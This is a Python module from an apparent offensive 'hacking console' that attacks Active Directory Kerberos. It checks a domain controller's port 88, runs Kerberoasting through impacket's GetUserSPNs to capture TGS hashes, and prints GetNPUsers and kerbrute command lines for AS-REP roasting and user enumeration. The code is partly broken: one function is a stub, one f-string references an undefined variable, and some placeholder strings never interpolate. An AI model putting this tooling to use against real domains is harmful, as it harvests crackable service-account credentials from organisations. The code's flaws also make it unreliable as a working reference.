# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/net_kerberos_enum.py — NEW FILE. Kerberos enum — Kerberoast, AS-REP.
import socket
import struct
import os
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "net_kerberos_enum",
    "category": "recon",
    "description": "Kerberos enumeration — Kerberoast, AS-REP roast, user discovery",
    "short_desc": "Kerberos enum/roast",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "DC": None,          # domain controller IP or hostname
    "DOMAIN": "",
    "USER": "",
    "PASSWORD": "",
    "MODE": "info",      # info | userenum | kerberoast | asreproast
    "WORDLIST": "",      # for userenum
    "TIMEOUT": "5",
}
REQUIRED = ["DC", "DOMAIN"]

KRB_PORT = 88


def _kdc_probe(host, timeout=5):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, KRB_PORT))
        s.close()
        return True
    except Exception:
        return False


def _asrep_request(realm, username, dc, timeout=5):
    """Send a minimal AS-REQ to test if user exists and is roastable (no preauth)."""
    # AS-REQ — simplified, no encryption
    # For real roasting use impacket; this is a probe
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        # minimal AS-REQ bytes — this is a stub
        # full AS-REQ requires full ASN.1 DER encoding which is complex
        # using impacket is better if available
        try:
            from impacket.krb5.asn1 import AS_REQ, seq_set, seq_set_iter
            from impacket.krb5 import constants
            from impacket.krb5.types import Principal, KerberosTime
            from impacket.krb5.kerberosv5 import sendReceive
            import datetime
            from impacket.krb5.asn1 import AS_REQ
            info(f"using impacket for {username}...")
            # impacket's GetTGT uses proper AS-REQ
            return "impacket_available"
        except ImportError:
            return "impacket_not_installed"
    except Exception as e:
        return str(e)


def run(options, findings=None):
    dc = options["DC"].strip()
    domain = options["DOMAIN"].strip()
    user = options.get("USER", "").strip()
    mode = options.get("MODE", "info").lower()
    timeout = int(options.get("TIMEOUT", "5"))

    module("KERBEROS ENUMERATION")
    info(f"DC: {dc}")
    info(f"Domain: {domain}")
    info(f"Mode: {mode}")

    # 1. Check KDC reachability
    divider()
    info(f"checking KDC on port {KRB_PORT}...")
    if _kdc_probe(dc, timeout):
        found(f"KDC reachable on {dc}:{KRB_PORT}")
        if findings:
            findings.add_host(dc)
    else:
        err(f"KDC not reachable on {dc}:{KRB_PORT}")
        info("is this really a Domain Controller?")
        return

    # 2. Try impacket if available
    divider()
    try:
        import impacket
        info("impacket installed — full Kerberos attacks available")
        impacket_ok = True
    except ImportError:
        warn("impacket NOT installed — install: pip install impacket")
        info("without impacket: limited to basic KDC check")
        impacket_ok = False

    if not impacket_ok:
        info("next steps (once impacket installed):")
        info(f"  - kerberoast: GetUserSPNs.py {domain}/{user}:{password} -dc-ip {dc} -request")
        info(f"  - asreproast: GetNPUsers.py {domain}/ -dc-ip {dc} -usersfile users.txt -format hashcat")
        info(f"  - user enum: ./kerbrute userenum --dc {dc} -d {domain} users.txt")
        return

    # 3. mode-specific
    divider()
    if mode == "info":
        info("kerberos KDC info:")
        try:
            from impacket.krb5.types import Principal
            from impacket.krb5 import constants
            info(f"realm: {domain.upper()}")
            info(f"KDC: {dc}:{KRB_PORT}")
            info("use MODE=kerberoast | asreproast | userenum for attacks")
        except Exception as e:
            warn(f"error: {e}")

    elif mode == "kerberoast":
        info("kerberoast — needs valid user credentials")
        if not user or not options.get("PASSWORD", "").strip():
            warn("USER and PASSWORD required for kerberoast")
            return
        info(f"authenticated as: {user}")
        info("running kerberoast...")
        try:
            from impacket.examples import GetUserSPNs
            import subprocess
            result = subprocess.run(
                ["python3", "-m", "impacket.examples.GetUserSPNs",
                 f"{domain}/{user}:{options['PASSWORD']}",
                 "-dc-ip", dc, "-request"],
                capture_output=True, text=True, timeout=60
            )
            print(result.stdout[:2000])
            if result.stdout and "$krb5tgs$" in result.stdout:
                found("KERBEROAST: got TGS tickets")
                if findings:
                    findings.add_vuln({
                        "type": "kerberoastable_accounts",
                        "url": dc,
                        "detail": "TGS hashes captured",
                    }, severity="HIGH")
        except Exception as e:
            warn(f"kerberoast error: {e}")
            info("manual: python3 -m impacket.examples.GetUserSPNs {domain}/{user}:{pass} -dc-ip {dc} -request")

    elif mode == "asreproast":
        info("asreproast — checking users without preauth")
        info("manual: python3 -m impacket.examples.GetNPUsers {domain}/ -dc-ip {dc} -usersfile users.txt -format hashcat")
        info("note: needs a user list — provide WORDLIST or users.txt")

    divider()
    success("Kerberos check complete")
